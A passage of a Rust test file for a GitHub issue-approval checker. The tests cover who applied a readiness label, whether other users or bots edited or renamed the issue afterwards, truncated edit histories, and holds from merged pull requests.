        refused(edited_after(LABELED))
    );
}

#[test]
fn renames_before_the_label_in_force_are_ignored() {
    let answer = events_reply(
        &[
            rename_event("2026-10-04T08:30:00Z", "eve"),
            ready_on("2026-10-04T09:00:00Z", "tom"),
            ready_off("2026-10-04T09:10:00Z", "tom"),
            rename_event("2026-10-04T09:30:00Z", NOBODY),
            ready_on(LABELED, "tom"),
        ],
        None,
        &creation_only("eve"),
    );
    assert_eq!(approval_of(&answer, &["tom"]), approved(LABELED, "tom"));
}

#[test]
fn a_rename_in_the_same_second_as_the_label_counts_as_after_it() {
    let stranger = events_reply(
        &[ready_on(LABELED, "tom"), rename_event(LABELED, "eve")],
        None,
        &creation_only("eve"),
    );
    assert_eq!(
        approval_of(&stranger, &["tom"]),
        refused(edited_after(LABELED))
    );
    let instructor = events_reply(
        &[
            rename_event("2026-10-04T09:59:59Z", "eve"),
            ready_on(LABELED, "tom"),
            rename_event(LABELED, "tom"),
        ],
        None,
        &creation_only("eve"),
    );
    assert_eq!(approval_of(&instructor, &["tom"]), approved(LABELED, "tom"));
}

#[test]
fn labels_and_renames_share_the_page_and_the_label_in_force_is_enough() {
    let mut events = vec![
        rename_event("2026-10-04T09:59:59Z", "eve"),
        ready_on(LABELED, "tom"),
    ];
    events.extend(renames_after_label(98));
    let answer = approval_reply(&events, 400, None, &creation_only("eve"));
    assert_eq!(approval_of(&answer, &["tom"]), approved(LABELED, "tom"));

    let mut oldest = vec![ready_on(LABELED, "tom")];
    oldest.extend(renames_after_label(99));
    let cut = approval_reply(&oldest, 400, None, &creation_only("eve"));
    assert_eq!(
        approval_of(&cut, &["tom"]),
        refused(timeline_short(LABELED))
    );

    let mut with_stranger = events.clone();
    with_stranger[50] = rename_event("2026-10-04T10:20:00Z", "eve");
    let seen = approval_reply(&with_stranger, 400, None, &creation_only("eve"));
    assert_eq!(approval_of(&seen, &["tom"]), refused(edited_after(LABELED)));
}

#[test]
fn a_page_of_renames_without_the_label_is_a_missing_label_history_not_a_stranger_edit() {
    let events: Vec<Value> = (0..100).map(|_| rename_event(AFTER, "eve")).collect();
    let answer = approval_reply(&events, 150, None, &creation_only("eve"));
    assert_eq!(
        approval_of(&answer, &["tom"]),
        refused(Refusal::LabelHistoryIncomplete)
    );
}

fn edit_times(hour: usize, n: usize) -> Vec<String> {
    (0..n)
        .map(|i| format!("2026-10-04T{}:{}:{}Z", pad(hour), pad(i / 60), pad(i % 60)))
        .collect()
}

#[test]
fn a_hundred_edits_with_the_oldest_shown_before_the_label_are_judged_by_the_visible_ones() {
    let times = edit_times(9, 99);
    let mut history: Vec<Edit> = times.iter().map(|t| e(t, "tom")).collect();
    history.push(e(AFTER, "tom"));
    let events = || vec![ready_on(LABELED, "tom")];
    let answer = events_reply(&events(), Some(e(AFTER, "tom")), &history);
    assert_eq!(approval_of(&answer, &["tom"]), approved(LABELED, "tom"));

    let mut with_stranger: Vec<Edit> = history[..99].to_vec();
    with_stranger.push(e(AFTER, "eve"));
    let refused_answer = events_reply(&events(), Some(e(AFTER, "eve")), &with_stranger);
    assert_eq!(
        approval_of(&refused_answer, &["tom"]),
        refused(edited_after(LABELED))
    );
}

#[test]
fn a_hundred_edits_all_after_the_label_cannot_be_judged() {
    let times = seconds_after_label(100);
    let history: Vec<Edit> = times.iter().map(|t| e(t, "tom")).collect();
    let answer = events_reply(
        &[ready_on(LABELED, "tom")],
        Some(e(&times[99], "tom")),
        &history,
    );
    assert_eq!(
        approval_of(&answer, &["tom"]),
        refused(history_cut(LABELED))
    );
}

#[test]
fn a_total_above_the_page_is_judged_when_the_oldest_shown_entry_is_before_the_label() {
    let last = Some(e(LATER, "tom"));
    let run = |nodes: &[Edit]| {
        approval_of(
            &approval_reply_raw(&[ready_on(LABELED, "tom")], 1, last, nodes, 150),
            &["tom"],
        )
    };
    assert_eq!(
        run(&[
            e(LATER, "tom"),
            e(AFTER, "tom"),
            e("2026-10-04T09:30:00Z", "tom")
        ]),
        approved(LABELED, "tom")
    );
    assert_eq!(
        run(&[e(LATER, "tom"), e(LABELED, "tom")]),
        refused(history_cut(LABELED))
    );
    assert_eq!(
        run(&[e(LATER, "tom"), e(AFTER, "tom")]),
        refused(history_cut(LABELED))
    );
}

#[test]
fn a_cut_page_still_needs_its_newest_entry_to_be_the_last_edit() {
    let times = edit_times(9, 99);
    let mut nodes: Vec<Edit> = vec![e(LATER, "tom")];
    nodes.extend(times.iter().rev().map(|t| e(t, "tom")));
    assert_eq!(nodes.len(), 100);
    let run = |last: Edit| {
        approval_of(
            &approval_reply_raw(&[ready_on(LABELED, "tom")], 1, Some(last), &nodes, 100),
            &["tom"],
        )
    };
    assert_eq!(run(e(LATER, "tom")), approved(LABELED, "tom"));
    assert_eq!(run(e(AFTER, "tom")), refused(history_cut(LABELED)));
    assert_eq!(run(e(LATER, "amy")), refused(history_cut(LABELED)));
}

#[test]
fn a_label_applied_by_an_actor_that_is_not_a_user_is_refused_whatever_its_login() {
    for typename in [
        "Bot",
        "Organization",
        "Mannequin",
        "EnterpriseUserAccount",
        "",
    ] {
        let mut event = ready_on(LABELED, "tom");
        event["actor"] = json!({"__typename": typename, "login": "tom"});
        let answer = events_reply(&[event], None, &creation_only("eve"));
        assert_eq!(
            approval_of(&answer, &["tom"]),
            refused(by_non_instructor(Some("tom"), LABELED)),
            "{typename}"
        );
    }
}

#[test]
fn an_actor_without_a_typename_is_not_an_instructor() {
    let mut event = ready_on(LABELED, "tom");
    event["actor"] = json!({"login": "tom"});
    let answer = events_reply(&[event], None, &creation_only("eve"));
    assert_eq!(
        approval_of(&answer, &["tom"]),
        refused(by_non_instructor(Some("tom"), LABELED))
    );
}

fn with_editor_typename(answer: &str, typename: &str) -> String {
    let mut json: Value = serde_json::from_str(answer).unwrap();
    json["data"]["repository"]["issue"]["userContentEdits"]["nodes"][0]["editor"]["__typename"] =
        json!(typename);
    json.to_string()
}

#[test]
fn a_body_edit_or_rename_by_something_that_is_not_a_user_after_the_label_is_refused() {
    let answer = events_reply(
        &[ready_on(LABELED, "tom")],
        Some(e(AFTER, "tom")),
        &[e(CREATED, "eve"), e(AFTER, "tom")],
    );
    assert_eq!(approval_of(&answer, &["tom"]), approved(LABELED, "tom"));
    for typename in ["Bot", "Mannequin", ""] {
        assert_eq!(
            approval_of(&with_editor_typename(&answer, typename), &["tom"]),
            refused(edited_after(LABELED)),
            "edit by {typename}"
        );
    }

    let mut rename = rename_event(AFTER, "tom");
    rename["actor"] = json!({"__typename": "Bot", "login": "tom"});
    let renamed = events_reply(
        &[ready_on(LABELED, "tom"), rename],
        None,
        &creation_only("eve"),
    );
    assert_eq!(
        approval_of(&renamed, &["tom"]),
        refused(edited_after(LABELED))
    );
}

#[test]
fn a_creation_entry_by_something_that_is_not_a_user_before_the_label_is_ignored() {
    let answer = events_reply(
        &[ready_on(LABELED, "tom")],
        None,
        &creation_only("dependabot"),
    );
    assert_eq!(
        approval_of(&with_editor_typename(&answer, "Bot"), &["tom"]),
        approved(LABELED, "tom")
    );
}

const APP_BOT: &str = "original-solutions-foundry[bot]";
const APP_SLUG: &str = "original-solutions-foundry";

#[test]
fn is_app_bot_matches_each_spelling_github_gives_one_app_and_not_a_user_of_its_slug() {
    assert!(is_app_bot(APP_BOT, None, APP_BOT));
    assert!(is_app_bot("Original-Solutions-Foundry[bot]", None, APP_BOT));
    assert!(is_app_bot("app/original-solutions-foundry", None, APP_BOT));
    assert!(is_app_bot(APP_SLUG, Some("Bot"), APP_BOT));
    assert!(is_app_bot(
        "ORIGINAL-SOLUTIONS-FOUNDRY",
        Some("Bot"),
        APP_BOT
    ));
    assert!(!is_app_bot(APP_SLUG, Some("User"), APP_BOT));
    assert!(!is_app_bot(APP_SLUG, None, APP_BOT));
    assert!(!is_app_bot("other-app[bot]", None, APP_BOT));
    assert!(!is_app_bot("app/other-app", None, APP_BOT));
    assert!(!is_app_bot("other-app", Some("Bot"), APP_BOT));
    assert!(!is_app_bot("original-solutions", Some("Bot"), APP_BOT));
    assert!(!is_app_bot(
        "app/original-solutions-foundry-2",
        None,
        APP_BOT
    ));
    assert!(!is_app_bot(APP_BOT, Some("User"), APP_BOT));
    assert!(!is_app_bot(
        "app/original-solutions-foundry",
        Some("User"),
        APP_BOT
    ));
    assert!(!is_app_bot("app/", None, "[bot]"));
    assert!(!is_app_bot("[bot]", None, "[bot]"));
}

fn approval_as(answer: &str, who: &[&str], bot: Option<&str>) -> Approval {
    let fake = FakeTracker::answering([Answer::ok(answer)]);
    let found = fake
        .approval(REPO, 6.into(), &names(who), &project_identity(bot).bots)
        .unwrap();
    assert_eq!(fake.calls(), vec![approval_call()]);
    found
}

#[test]
fn a_label_applied_by_the_projects_app_bot_approves_the_issue() {
    let answer = events_reply(
        &[ready_on(LABELED, bot(APP_SLUG))],
        None,
        &creation_only("eve"),
    );
    assert_eq!(
        approval_as(&answer, &["tom"], Some(APP_BOT)),
        approved(LABELED, APP_BOT)
    );
    assert_eq!(
        approval_as(&answer, &["tom"], None),
        refused(by_non_instructor(Some(APP_SLUG), LABELED))
    );
}

#[test]
fn a_body_edit_by_the_projects_app_bot_after_the_label_does_not_refuse_the_issue() {
    let answer = events_reply(
        &[ready_on(LABELED, "tom")],
        Some(e(AFTER, bot(APP_SLUG))),
        &[e(CREATED, "eve"), e(AFTER, bot(APP_SLUG))],
    );
    assert_eq!(
        approval_as(&answer, &["tom"], Some(APP_BOT)),
        approved(LABELED, "tom")
    );
    assert_eq!(
        approval_as(&answer, &["tom"], None),
        refused(edited_after(LABELED))
    );
}

#[test]
fn a_title_rename_by_the_projects_app_bot_after_the_label_does_not_refuse_the_issue() {
    let answer = events_reply(
        &[ready_on(LABELED, "tom"), rename_event(AFTER, bot(APP_SLUG))],
        None,
        &creation_only("eve"),
    );
    assert_eq!(
        approval_as(&answer, &["tom"], Some(APP_BOT)),
        approved(LABELED, "tom")
    );
    assert_eq!(
        approval_as(&answer, &["tom"], None),
        refused(edited_after(LABELED))
    );
}

#[test]
fn a_label_edit_or_rename_by_another_app_is_refused_though_the_projects_app_is_held() {
    let label = events_reply(
        &[ready_on(LABELED, bot("other-app"))],
        None,
        &creation_only("eve"),
    );
    assert_eq!(
        approval_as(&label, &["tom"], Some(APP_BOT)),
        refused(by_non_instructor(Some("other-app"), LABELED))
    );
    let edit = events_reply(
        &[ready_on(LABELED, "tom")],
        Some(e(AFTER, bot("other-app"))),
        &[e(CREATED, "eve"), e(AFTER, bot("other-app"))],
    );
    assert_eq!(
        approval_as(&edit, &["tom"], Some(APP_BOT)),
        refused(edited_after(LABELED))
    );
    let rename = events_reply(
        &[
            ready_on(LABELED, "tom"),
            rename_event(AFTER, bot("other-app")),
        ],
        None,
        &creation_only("eve"),
    );
    assert_eq!(
        approval_as(&rename, &["tom"], Some(APP_BOT)),
        refused(edited_after(LABELED))
    );
}

#[test]
fn a_bot_actor_named_like_an_instructor_is_refused_though_the_projects_app_is_held() {
    let label = events_reply(
        &[ready_on(LABELED, bot("tom"))],
        None,
        &creation_only("eve"),
    );
    assert_eq!(
        approval_as(&label, &["tom"], Some(APP_BOT)),
        refused(by_non_instructor(Some("tom"), LABELED))
    );
    let edit = events_reply(
        &[ready_on(LABELED, "tom")],
        Some(e(AFTER, bot("tom"))),
        &[e(CREATED, "eve"), e(AFTER, bot("tom"))],
    );
    assert_eq!(
        approval_as(&edit, &["tom"], Some(APP_BOT)),
        refused(edited_after(LABELED))
    );
    let rename = events_reply(
        &[ready_on(LABELED, "tom"), rename_event(AFTER, bot("tom"))],
        None,
        &creation_only("eve"),
    );
    assert_eq!(
        approval_as(&rename, &["tom"], Some(APP_BOT)),
        refused(edited_after(LABELED))
    );
    let person = events_reply(&[ready_on(LABELED, APP_SLUG)], None, &creation_only("eve"));
    assert_eq!(
        approval_as(&person, &["tom"], Some(APP_BOT)),
        refused(by_non_instructor(Some(APP_SLUG), LABELED))
    );
}

#[test]
fn the_text_check_counts_an_edit_or_rename_by_the_projects_app_bot_as_the_factorys_own() {
    let answer = events_reply(
        &[ready_on(LABELED, "tom"), rename_event(AFTER, bot(APP_SLUG))],
        Some(e(AFTER, bot(APP_SLUG))),
        &[e(CREATED, "eve"), e(AFTER, bot(APP_SLUG))],
    );
    let check = |bot: Option<&str>| {
        let fake = FakeTracker::answering([Answer::ok(answer.clone())]);
        let found = fake
            .text_check(
                REPO,
                6.into(),
                LABELED,
                &names(&["tom"]),
                &project_identity(bot).bots,
            )
            .unwrap();
        assert_eq!(fake.calls(), vec![approval_call()]);
        found
    };
    assert_eq!(check(Some(APP_BOT)), TextCheck::Unchanged);
    assert_eq!(check(None), TextCheck::Changed);
}

#[test]
fn a_claims_removal_of_the_label_by_the_projects_app_bot_is_the_claims() {
    let answer = events_reply(
        &[
            ready_on(LABELED, "tom"),
            ready_off(AFTER, bot(APP_SLUG)),
            label_event("LabeledEvent", AFTER, bot(APP_SLUG), "factory:triage"),
        ],
        None,
        &creation_only("eve"),
    );
    let claimed = |bot: Option<&str>| {
        let fake = FakeTracker::answering([Answer::ok(answer.clone())]);
        let found = fake
            .claimed_approval(REPO, 6.into(), &project_identity(bot), &names(&["tom"]))
            .unwrap();
        assert_eq!(fake.calls(), vec![approval_call()]);
        found
    };
    assert_eq!(claimed(Some(APP_BOT)), approved(LABELED, "tom"));
    assert_eq!(claimed(None), refused(Refusal::LabelNotFound));
    assert_eq!(
        claimed(Some("other-app[bot]")),
        refused(Refusal::LabelNotFound)
    );
}

#[test]
fn approval_for_a_repo_that_is_not_owner_name_makes_no_call() {
    let fake = FakeTracker::new();
    let error = fake
        .approval("softfac", 6.into(), &names(&["tom"]), &[])
        .unwrap_err();
    assert!(
        matches!(&error, TrackerError::Other { kind: OtherKind::Parse, message: m } if m.contains("returned unexpected output")),
        "{error}"
    );
    assert!(fake.calls().is_empty());
}

fn text_check_of(answer: &str, since: &str, who: &[&str]) -> TextCheck {
    let fake = FakeTracker::answering([Answer::ok(answer)]);
    let found = fake
        .text_check(REPO, 6.into(), since, &names(who), &[])
        .unwrap();
    assert_eq!(fake.calls(), vec![approval_call()]);
    found
}

#[test]
fn text_check_tells_unchanged_from_changed_from_unjudged() {
    let instructors = events_reply(
        &[ready_on(LABELED, "tom"), rename_event(AFTER, "tom")],
        Some(e(AFTER, "tom")),
        &[e(CREATED, "eve"), e(AFTER, "tom")],
    );
    assert_eq!(
        text_check_of(&instructors, LABELED, &["tom"]),
        TextCheck::Unchanged
    );
    let renamed = events_reply(
        &[ready_on(LABELED, "tom"), rename_event(AFTER, "eve")],
        None,
        &creation_only("eve"),
    );
    assert_eq!(
        text_check_of(&renamed, LABELED, &["tom"]),
        TextCheck::Changed
    );
    let edited = events_reply(
        &[ready_on(LABELED, "tom")],
        Some(e(AFTER, NOBODY)),
        &[e(CREATED, "eve"), e(AFTER, NOBODY)],
    );
    assert_eq!(
        text_check_of(&edited, LABELED, &["tom"]),
        TextCheck::Changed
    );
}

#[test]
fn text_check_says_unjudged_when_the_histories_cannot_be_read_whole() {
    let times = seconds_after_label(100);
    let oldest_first: Vec<Edit> = times.iter().map(|t| e(t, "tom")).collect();
    let last = Some(e(&times[99], "tom"));
    let full = events_reply(&[ready_on(LABELED, "tom")], last, &oldest_first);
    assert_eq!(text_check_of(&full, LABELED, &["tom"]), TextCheck::Unjudged);
    let mut with_stranger = oldest_first.clone();
    with_stranger[50] = e(&times[50], "eve");
    let stranger = events_reply(&[ready_on(LABELED, "tom")], last, &with_stranger);
    assert_eq!(
        text_check_of(&stranger, LABELED, &["tom"]),
        TextCheck::Changed
    );
}

#[test]
fn text_check_ignores_who_applied_labels_but_not_bots() {
    let labelled = events_reply(
        &[
            ready_on(LABELED, "tom"),
            label_event("LabeledEvent", AFTER, "eve", "bug"),
        ],
        None,
        &creation_only("eve"),
    );
    assert_eq!(
        text_check_of(&labelled, LABELED, &["tom"]),
        TextCheck::Unchanged
    );
    let rename = rename_event(AFTER, bot("tom"));
    let by_bot = events_reply(
        &[ready_on(LABELED, "tom"), rename],
        None,
        &creation_only("eve"),
    );
    assert_eq!(
        text_check_of(&by_bot, LABELED, &["tom"]),
        TextCheck::Changed
    );
}

#[test]
fn text_check_cannot_judge_histories_that_may_hide_something() {
    let times = seconds_after_label(100);
    let history: Vec<Edit> = times.iter().map(|t| e(t, "tom")).collect();
    let edits = events_reply(
        &[ready_on(LABELED, "tom")],
        Some(e(&times[99], "tom")),
        &history,
    );
    assert_eq!(
        text_check_of(&edits, LABELED, &["tom"]),
        TextCheck::Unjudged
    );

    let events: Vec<Value> = (0..100).map(|_| rename_event(AFTER, "tom")).collect();
    let full = approval_reply(&events, 150, None, &creation_only("eve"));
    assert_eq!(text_check_of(&full, LABELED, &["tom"]), TextCheck::Unjudged);
    let mut reaching = vec![rename_event("2026-10-04T09:00:00Z", "eve")];
    reaching.extend(events.into_iter().skip(1));
    let reaching_answer = approval_reply(&reaching, 150, None, &creation_only("eve"));
    assert_eq!(
        text_check_of(&reaching_answer, LABELED, &["tom"]),
        TextCheck::Unchanged
    );

    let stale = approval_reply_raw(
        &[ready_on(LABELED, "tom")],
        1,
        Some(e(AFTER, "tom")),
        &[e(CREATED, "eve")],
        1,
    );
    assert_eq!(
        text_check_of(&stale, LABELED, &["tom"]),
        TextCheck::Unjudged
    );
}

#[test]
fn a_cut_off_timeline_page_whose_oldest_event_is_exactly_at_since_cannot_be_judged() {
    let page = |oldest: &str| {
        let mut events = vec![rename_event(oldest, "tom")];
        events.extend((0..99).map(|_| rename_event(AFTER, "tom")));
        approval_reply(&events, 150, None, &creation_only("eve"))
    };
    assert_eq!(
        text_check_of(&page(LABELED), LABELED, &["tom"]),
        TextCheck::Unjudged
    );
    assert_eq!(
        text_check_of(&page(AFTER), LABELED, &["tom"]),
        TextCheck::Unjudged
    );
    assert_eq!(
        text_check_of(&page("2026-10-04T09:59:59Z"), LABELED, &["tom"]),
        TextCheck::Unchanged
    );
}

#[test]
fn each_half_of_the_timeline_cut_off_rule_alone_stops_the_judgement() {
    let renames = |n: usize| -> Vec<Value> { (0..n).map(|_| rename_event(AFTER, "tom")).collect() };
    let full = approval_reply(&renames(100), 100, None, &creation_only("eve"));
    assert_eq!(text_check_of(&full, LABELED, &["tom"]), TextCheck::Unjudged);
    let short = approval_reply(&renames(99), 120, None, &creation_only("eve"));
    assert_eq!(
        text_check_of(&short, LABELED, &["tom"]),
        TextCheck::Unjudged
    );
    let whole = approval_reply(&renames(99), 99, None, &creation_only("eve"));
    assert_eq!(
        text_check_of(&whole, LABELED, &["tom"]),
        TextCheck::Unchanged
    );
}

#[test]
fn text_check_is_changed_for_a_stranger_edit_or_rename_at_or_after_the_moment() {
    let edited = |at: &str, who: Who<'static>| {
        events_reply(
            &[ready_on(LABELED, "tom")],
            Some(e(at, who)),
            &[e(CREATED, "eve"), e(at, who)],
        )
    };
    let renamed = |at: &str, who: Who<'static>| {
        events_reply(
            &[ready_on(LABELED, "tom"), rename_event(at, who)],
            None,
            &creation_only("eve"),
        )
    };
    for at in [LABELED, AFTER] {
        for who in [Who::User("eve"), NOBODY] {
            assert_eq!(
                text_check_of(&edited(at, who), LABELED, &["tom"]),
                TextCheck::Changed
            );
            assert_eq!(
                text_check_of(&renamed(at, who), LABELED, &["tom"]),
                TextCheck::Changed
            );
        }
    }
    assert_eq!(
        text_check_of(
            &edited("2026-10-04T09:59:59Z", Who::User("eve")),
            LABELED,
            &["tom"]
        ),
        TextCheck::Unchanged
    );
    assert_eq!(
        text_check_of(
            &renamed("2026-10-04T09:59:59Z", Who::User("eve")),
            LABELED,
            &["tom"]
        ),
        TextCheck::Unchanged
    );
}

#[test]
fn text_check_with_a_timestamp_that_is_not_githubs_form_makes_no_call() {
    for since in ["", "2026-10-04 10:00:00Z", "2026-10-04T10:00:00", "now"] {
        let fake = FakeTracker::new();
        let error = fake
            .text_check(REPO, 6.into(), since, &names(&["tom"]), &[])
            .unwrap_err();
        assert!(
            is_parse_error_of(Some(error), &args(&["api", "graphql"])),
            "{since}"
        );
        assert!(fake.calls().is_empty(), "{since}");
    }
}

#[test]
fn text_check_errors_are_typed() {
    let bad = FakeTracker::answering([Answer::ok("not json")]);
    let parse = bad
        .text_check(REPO, 6.into(), LABELED, &names(&["tom"]), &[])
        .unwrap_err();
    assert!(is_parse_error_of(Some(parse), &approval_call()));

    let failed = FakeTracker::answering([Answer::fail(1, "HTTP 502")]);
    let error = failed
        .text_check(REPO, 6.into(), LABELED, &names(&["tom"]), &[])
        .unwrap_err();
    assert!(
        matches!(&error, TrackerError::Other { kind: OtherKind::NoAnswer, message: m } if m.contains("exited with status 1")),
        "{error}"
    );

    let answer = events_reply(
        &[ready_on(LABELED, "tom")],
        Some(e("later", "tom")),
        &creation_only("tom"),
    );
    let malformed = FakeTracker::answering([Answer::ok(answer)]);
    let error = malformed
        .text_check(REPO, 6.into(), LABELED, &names(&["tom"]), &[])
        .unwrap_err();
    assert!(is_parse_error_of(Some(error), &approval_call()));
}

fn edited_since_of(answer: &str, since: &str) -> bool {
    let fake = FakeTracker::answering([Answer::ok(answer)]);
    let found = fake.text_edited_since(REPO, 6.into(), since).unwrap();
    assert_eq!(fake.calls(), vec![approval_call()]);
    found
}

#[test]
fn text_edited_since_is_false_when_nothing_touched_the_text_at_or_after_the_moment() {
    let answer = events_reply(
        &[
            rename_event("2026-10-04T09:00:00Z", "eve"),
            ready_on(LABELED, "tom"),
            label_event("LabeledEvent", AFTER, "eve", "bug"),
        ],
        Some(e("2026-10-04T09:59:59Z", "tom")),
        &[e(CREATED, "eve"), e("2026-10-04T09:59:59Z", "tom")],
    );
    assert!(!edited_since_of(&answer, LABELED));
}

#[test]
fn text_edited_since_is_true_for_any_edit_or_rename_at_or_after_the_moment_even_an_instructors() {
    for at in [LABELED, AFTER] {
        let edited = events_reply(
            &[ready_on(LABELED, "tom")],
            Some(e(at, "tom")),
            &[e(CREATED, "eve"), e(at, "tom")],
        );
        assert!(edited_since_of(&edited, LABELED), "edit at {at}");
        let renamed = events_reply(
            &[ready_on(LABELED, "tom"), rename_event(at, "tom")],
            None,
            &creation_only("eve"),
        );
        assert!(edited_since_of(&renamed, LABELED), "rename at {at}");
    }
}

#[test]
fn text_edited_since_is_true_when_the_timeline_may_hide_a_rename() {
    let events: Vec<Value> = (0..100)
        .map(|i| {
            label_event(
                "LabeledEvent",
                &format!("2026-10-04T11:{}:{}Z", pad(i / 60), pad(i % 60)),
                "eve",
                "bug",
            )
        })
        .collect();
    let answer = approval_reply(&events, 150, None, &creation_only("eve"));
    assert!(edited_since_of(&answer, LABELED));
}

#[test]
fn text_edited_since_refuses_a_moment_that_is_not_a_github_timestamp() {
    let fake = FakeTracker::new();
    let error = fake
        .text_edited_since(REPO, 6.into(), "yesterday")
        .unwrap_err();
    assert!(
        matches!(&error, TrackerError::Other { kind: OtherKind::Parse, message: m } if m.contains("returned unexpected output"))
    );
    assert!(fake.calls().is_empty());
}

mod merged_hold_of_an_issue {
    use super::*;

    const MERGED: &str = LABELED;

    fn asked() -> (BTreeSet<u64>, BTreeSet<String>) {
        (
            BTreeSet::from([12]),
            BTreeSet::from(["fac/6-1".to_string()]),
        )
    }

    fn reply(pull: Value, on_branch: Value, edits: Value) -> Value {
        let newest = edits["nodes"][0].clone();
        json!({"data": {"repository": {
            "issue": {
                "lastEditedAt": newest["editedAt"],
                "editor": newest["editor"],
                "userContentEdits": edits,
            },
            "p12": pull,
            "b0": on_branch,
        }}})
    }

    fn pull(state: &str, merged_at: Option<&str>) -> Value {
        json!({"number": 12, "state": state, "mergedAt": merged_at})
    }

    fn on_branch(pulls: &[(u64, &str, bool)], total: usize) -> Value {
        let nodes: Vec<Value> = pulls
                .iter()
                .map(|(number, at, fork)| {
                    json!({"number": number, "mergedAt": at, "isCrossRepository": fork})
                })
                .collect();
        json!({"totalCount": total, "nodes": nodes})
    }

    fn created() -> Value {
        edits_json(&newest_first(&[e(CREATED, "tom")]), 1)
    }

    fn read(answer: Value) -> (Result<MergedHold, TrackerError>, Vec<Vec<String>>) {
        let fake = FakeTracker::answering([Answer::ok(answer.to_string())]);
        let (prs, branches) = asked();
        let found = fake.merged_hold(REPO, 6.into(), &prs, &branches, &names(&["Tom"]));
        (found, fake.calls())
    }

    fn found(answer: Value) -> MergedHold {
        read(answer).0.unwrap()
    }

    fn held(number: u64, at: &str) -> MergedHold {
        MergedHold::Held(MergedPull {
            number,
            merged_at: at.into(),
        })
    }

    #[test]
    fn asks_for_every_pull_request_branch_and_edit_in_one_call() {
        let (answer, calls) = read(reply(
            pull("MERGED", Some(MERGED)),
            on_branch(&[], 0),
            created(),
        ));
        assert_eq!(answer.unwrap(), held(12, MERGED));
        assert_eq!(calls.len(), 1);
        let call = calls[0].join(" ");
        for part in [
            "p12: pullRequest(number: 12) { number state mergedAt }",
            "b0: pullRequests(headRefName: $b0, states: [MERGED], first: 100)",
            "$b0: String!",
            "b0=fac/6-1",
            "issue(number: $number)",
            "userContentEdits(first: 100)",
        ] {
            assert!(call.contains(part), "{part} is not in {call}");
        }
    }

    #[test]
    fn reads_nothing_for_an_issue_whose_runs_name_no_work() {
        let fake = FakeTracker::new();
        assert_eq!(
            fake.merged_hold(
                REPO,
                6.into(),
                &BTreeSet::new(),
                &BTreeSet::new(),
                &names(&["tom"])
            )
            .unwrap(),
            MergedHold::Clear
        );
        assert!(fake.calls().is_empty());
    }

    #[test]
    fn is_clear_while_no_pull_request_of_a_run_has_merged() {
        for state in ["OPEN", "CLOSED"] {
            assert_eq!(
                found(reply(pull(state, None), on_branch(&[], 0), created())),
                MergedHold::Clear
            );
        }
    }

    #[test]
    fn counts_a_merged_pull_request_on_a_branch_but_not_one_from_a_fork() {
        assert_eq!(
            found(reply(
                pull("CLOSED", None),
                on_branch(&[(14, AFTER, false), (15, LATER, true)], 2),
                created(),
            )),
            held(14, AFTER)
        );
    }

    #[test]
    fn is_lifted_only_by_an_instructors_edit_after_the_newest_merge() {
        let after_two_merges = |edits: &[Edit]| {
            found(reply(
                pull("MERGED", Some(MERGED)),
                on_branch(&[(12, MERGED, false), (14, AFTER, false)], 2),
                edits_json(&newest_first(edits), edits.len()),
            ))
        };
        for (at, by, lifted) in [
            (LATER, "tom", true),
            (LATER, "eve", false),
            (AFTER, "tom", false),
            (LABELED, "tom", false),
            (BEFORE, "tom", false),
        ] {
            let expected = if lifted {
                MergedHold::Clear
            } else {
                held(14, AFTER)
            };
            assert_eq!(
                after_two_merges(&[e(CREATED, "eve"), e(at, by)]),
                expected,
                "{by} at {at}"
            );
        }
    }

    #[test]
    fn an_app_that_carries_an_instructors_login_lifts_nothing() {
        assert_eq!(
            found(reply(
                pull("MERGED", Some(MERGED)),
                on_branch(&[], 0),
                edits_json(
                    &newest_first(&[e(CREATED, "tom"), e(AFTER, Who::Bot("tom"))]),
                    2
                ),
            )),
            held(12, MERGED)
        );
    }

    #[test]
    fn a_list_of_edits_cut_off_before_the_merge_is_not_judged() {
        let cut = |oldest: &str| {
            found(reply(
                pull("MERGED", Some(MERGED)),
                on_branch(&[], 0),
                edits_json(&newest_first(&[e(oldest, "eve"), e(LATER, "eve")]), 150),
            ))
        };
        assert_eq!(
            cut(AFTER),
            MergedHold::EditsCut(MergedPull {
                number: 12,
                merged_at: MERGED.into()
            })
        );
        assert_eq!(cut(BEFORE), held(12, MERGED));
    }

    #[test]
    fn an_answer_that_leaves_something_out_is_an_error() {
        let whole = reply(pull("MERGED", Some(MERGED)), on_branch(&[], 0), created());
        let without = |path: &str| {
            let mut answer = whole.clone();
            answer["data"]["repository"]
                .as_object_mut()
                .unwrap()
                .remove(path);
            answer
        };
        for (what, answer) in [
            ("the pull request", without("p12")),
            ("the branch", without("b0")),
            ("the issue", without("issue")),
            (
                "the merge time",
                reply(pull("MERGED", None), on_branch(&[], 0), created()),
            ),
            (
                "a known state",
                reply(pull("QUEUED", None), on_branch(&[], 0), created()),
            ),
            (
                "a merge time in UTC",
                reply(
                    pull("MERGED", Some("yesterday")),
                    on_branch(&[], 0),
                    created(),
                ),
            ),
            (
                "every pull request on the branch",
                reply(
                    pull("CLOSED", None),
                    on_branch(&[(14, AFTER, false)], 101),
                    created(),
                ),
            ),
            (
                "an edit time in UTC",
                reply(
                    pull("CLOSED", None),
                    on_branch(&[], 0),
                    edits_json(&newest_first(&[e("yesterday", "tom")]), 1),
                ),
            ),
        ] {
            let (found, calls) = read(answer);
            assert!(is_parse_error_of(found.err(), &calls[0]), "without {what}");
        }
    }
}

#[test]
fn approval_sends_one_graphql_call_for_the_issue_and_uses_the_instructors_it_is_given() {
    let answer = json!({"data": {"repository": {"issue": {
        "timelineItems": {
            "totalCount": 1,
            "nodes": [ready_on("2026-10-04T11:36:21Z", "rawphp")],
        },
        "lastEditedAt": null,
        "editor": null,
        "userContentEdits": edits_json(&[e("2026-10-04T09:50:06Z", "outsider")], 1),
    }}}})
    .to_string();
    let fake = FakeTracker::answering([Answer::ok(answer)]);
    let found = fake
        .approval(REPO, 10.into(), &names(&["rawphp"]), &[])
        .unwrap();
    assert_eq!(found, approved("2026-10-04T11:36:21Z", "rawphp"));
    let calls = fake.calls();
    assert_eq!(calls.len(), 1);
    assert_eq!(calls[0][..2], args(&["api", "graphql"])[..]);
    assert!(calls[0].contains(&"number=10".to_string()));
}

